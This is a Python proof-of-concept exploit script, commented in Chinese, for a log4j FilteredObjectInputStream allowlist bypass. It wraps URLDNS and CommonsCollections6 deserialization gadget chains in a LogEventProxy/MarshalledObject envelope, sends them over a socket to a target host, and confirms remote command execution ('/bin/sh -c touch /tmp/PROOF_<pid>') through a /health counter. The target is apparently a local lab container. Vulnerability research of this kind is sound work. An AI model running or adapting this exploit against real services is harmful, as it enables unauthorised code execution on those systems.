#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""proof.py -- 证明漏洞来自 log4j FilteredObjectInputStream 白名单绕过。

对同一台靶机做三组对照，用 /health 计数判定：

  C1 裸 URLDNS（顶层就是 java.net.URL，不套信封）
     -> 预期 rejected +1  （FOIS 白名单在拦截）
  C2 信封 URLDNS（包在 LogEventProxy -> MarshalledObject -> objBytes 里）
     -> 预期 accepted +1  （绕过生效：内层流无过滤）
  C3 信封 CC6（touch /tmp/PROOF_<pid>）
     -> 预期 accepted +1  + 容器内出现证明文件（RCE）

另附字节级证据：打印信封 payload 外层对象图里 FOIS 能看到的类名，
应只有 LogEventProxy / MarshalledObject / [B 三个白名单类。

用法：
  python3 tools/proof.py -t 127.0.0.1 -p 5514 \
      --health http://127.0.0.1:8081/health
"""

import argparse
import os
import socket
import struct
import sys
import time
import urllib.request

from envelope import log_event_proxy
from chains import cc6, urldns
from jser import MAGIC, frame


# --------------------------------------------------------------------------- #
# 字节级证据：遍历外层对象图，收集类名（byte[] 内容视为不透明，不深入）
# --------------------------------------------------------------------------- #
TC_NULL = 0x70
TC_REFERENCE = 0x71
TC_CLASSDESC = 0x72
TC_OBJECT = 0x73
TC_STRING = 0x74
TC_ARRAY = 0x75
TC_CLASS = 0x76
TC_BLOCKDATA = 0x77
TC_ENDBLOCKDATA = 0x78

PRIM = {"Z": 1, "B": 1, "C": 2, "S": 2, "I": 4, "J": 8, "F": 4, "D": 8}


class Reader:
    def __init__(self, data):
        self.data = data
        self.pos = 0

    def take(self, n):
        b = self.data[self.pos:self.pos + n]
        if len(b) != n:
            raise ValueError("stream truncated")
        self.pos += n
        return b

    def u1(self):
        return self.take(1)[0]

    def u2(self):
        return struct.unpack(">H", self.take(2))[0]

    def u4(self):
        return struct.unpack(">I", self.take(4))[0]

    def i8(self):
        return struct.unpack(">q", self.take(8))[0]

    def utf(self):
        n = self.u2()
        return self.take(n).decode("utf-8", "replace")


def _classdesc(r, names):
    m = r.u1()
    if m == TC_REFERENCE:
        r.u4()
        return None
    assert m == TC_CLASSDESC
    name = r.utf()
    r.i8()
    flags = r.u1()
    nfields = r.u2()
    fields = []
    for _ in range(nfields):
        tc = chr(r.u1())
        fname = r.utf()
        tstr = None
        if tc in ("L", "["):
            assert r.u1() == TC_STRING
            tstr = r.utf()
        fields.append((tc, fname, tstr))
    assert r.u1() == TC_ENDBLOCKDATA
    names.append(name)
    sup = r.data[r.pos]
    if sup == TC_NULL:
        r.pos += 1
    elif sup == TC_CLASSDESC:
        _classdesc(r, names)
    elif sup == TC_REFERENCE:
        r.pos += 1
        r.u4()
    else:
        raise ValueError("unexpected superclass marker %#x" % sup)
    return name, flags, fields


def _value(r, names):
    m = r.data[r.pos]
    if m == TC_NULL:
        r.pos += 1
    elif m == TC_REFERENCE:
        r.pos += 1
        r.u4()
    elif m == TC_STRING:
        r.pos += 1
        r.utf()
    elif m == TC_CLASS:
        r.pos += 1
        _classdesc(r, names)
    elif m == TC_OBJECT:
        r.pos += 1
        res = _classdesc(r, names)
        if res is None:
            return
        _name, flags, fields = res
        for tc, _fname, _tstr in fields:
            if tc in PRIM:
                r.take(PRIM[tc])
            else:
                _value(r, names)
        if flags & 0x01:
            while r.data[r.pos] != TC_ENDBLOCKDATA:
                _value(r, names)
            r.pos += 1
    elif m == TC_ARRAY:
        r.pos += 1
        res = _classdesc(r, names)
        if res is None:
            n = r.u4()
            r.take(n)  # 引用型描述符的数组当作不透明跳过（本工具 payload 不会出现）
            return
        name, flags, fields = res
        n = r.u4()
        if name == "[B":
            r.take(n)  # 原语数组内容不透明，FOIS 也看不到
        else:
            for _ in range(n):
                _value(r, names)
    elif m == TC_BLOCKDATA:
        r.pos += 1
        r.take(r.u1())
    elif m == TC_ENDBLOCKDATA:
        r.pos += 1
    else:
        raise ValueError("unexpected marker %#x" % m)


def outer_classes(payload):
    """返回外层对象图里出现的类名（不进入任何 byte[] 内容）。"""
    assert payload[:4] == MAGIC
    r = Reader(payload)
    r.pos = 4
    names = []
    while r.pos < len(payload):
        _value(r, names)
    return names


# --------------------------------------------------------------------------- #
# 对照实验
# --------------------------------------------------------------------------- #
def send_frame(host, port, payload):
    with socket.create_connection((host, port), timeout=10) as s:
        s.sendall(payload)
        try:
            s.shutdown(socket.SHUT_WR)
        except OSError:
            pass


def get_health(url):
    with urllib.request.urlopen(url, timeout=5) as resp:
        return resp.read().decode("utf-8", "replace")


def parse_health(text):
    import json
    return json.loads(text)


def main():
    ap = argparse.ArgumentParser(description="prove FOIS allowlist bypass")
    ap.add_argument("-t", "--target", required=True)
    ap.add_argument("-p", "--port", type=int, default=5514)
    ap.add_argument("--health", required=True, help="gateway /health URL")
    args = ap.parse_args()

    print("== 字节级证据：信封 payload 外层对象图（FOIS 可见的类）==")
    env_payload = MAGIC + log_event_proxy(urldns("localhost"))
    for name in outer_classes(env_payload):
        print("   -", name)
    print()

    raw_url = MAGIC + urldns("localhost")
    env_url = MAGIC + log_event_proxy(urldns("localhost"))
    env_cc6 = MAGIC + log_event_proxy(cc6(["/bin/sh", "-c", "touch /tmp/PROOF_%d" % os.getpid()]))

    h0 = parse_health(get_health(args.health))
    print("health before:", h0)
    print()

    def trial(name, payload, h_before):
        """发送后轮询 /health，直到 accepted+rejected 发生变化。"""
        base = h_before["accepted"] + h_before["rejected"]
        send_frame(args.target, args.port, frame(payload))
        deadline = time.time() + 20
        h = h_before
        while time.time() < deadline:
            h = parse_health(get_health(args.health))
            if h["accepted"] + h["rejected"] != base:
                print("[%s] frames=%s accepted=%s rejected=%s last=%r"
                      % (name, h["frames"], h["accepted"], h["rejected"],
                         h["last_message"]))
                return h
            time.sleep(0.3)
        print("[%s] TIMEOUT frames=%s accepted=%s rejected=%s"
              % (name, h["frames"], h["accepted"], h["rejected"]))
        return h

    print("== C1：裸 URLDNS（不套信封）==")
    h1 = trial("C1", raw_url, h0)
    c1_ok = h1["rejected"] == h0["rejected"] + 1
    print("   判定:", "PASS - FOIS 白名单拦截了 java.net.URL" if c1_ok
          else "FAIL - 预期 rejected +1")

    print("== C2：信封 URLDNS ==")
    h2 = trial("C2", env_url, h1)
    c2_ok = h2["accepted"] == h1["accepted"] + 1
    print("   判定:", "PASS - 信封绕过，内层流无过滤" if c2_ok
          else "FAIL - 预期 accepted +1")

    print("== C3：信封 CC6（touch /tmp/PROOF_%d）==" % os.getpid())
    h3 = trial("C3", env_cc6, h2)
    c3_ok = h3["accepted"] == h2["accepted"] + 1
    print("   判定:", "PASS - 反序列化被接受" if c3_ok else "FAIL - 预期 accepted +1")
    print("   请在靶机确认命令落地:")
    print("     sudo docker compose exec gateway ls -l /tmp/PROOF_%d" % os.getpid())

    print()
    print("结论:", "三组对照全部符合预期 -> 漏洞确为 FOIS 白名单被 "
          "MarshalledObject 绕过" if (c1_ok and c2_ok and c3_ok)
          else "有对照不符合预期，请检查靶机状态")


if __name__ == "__main__":
    main()
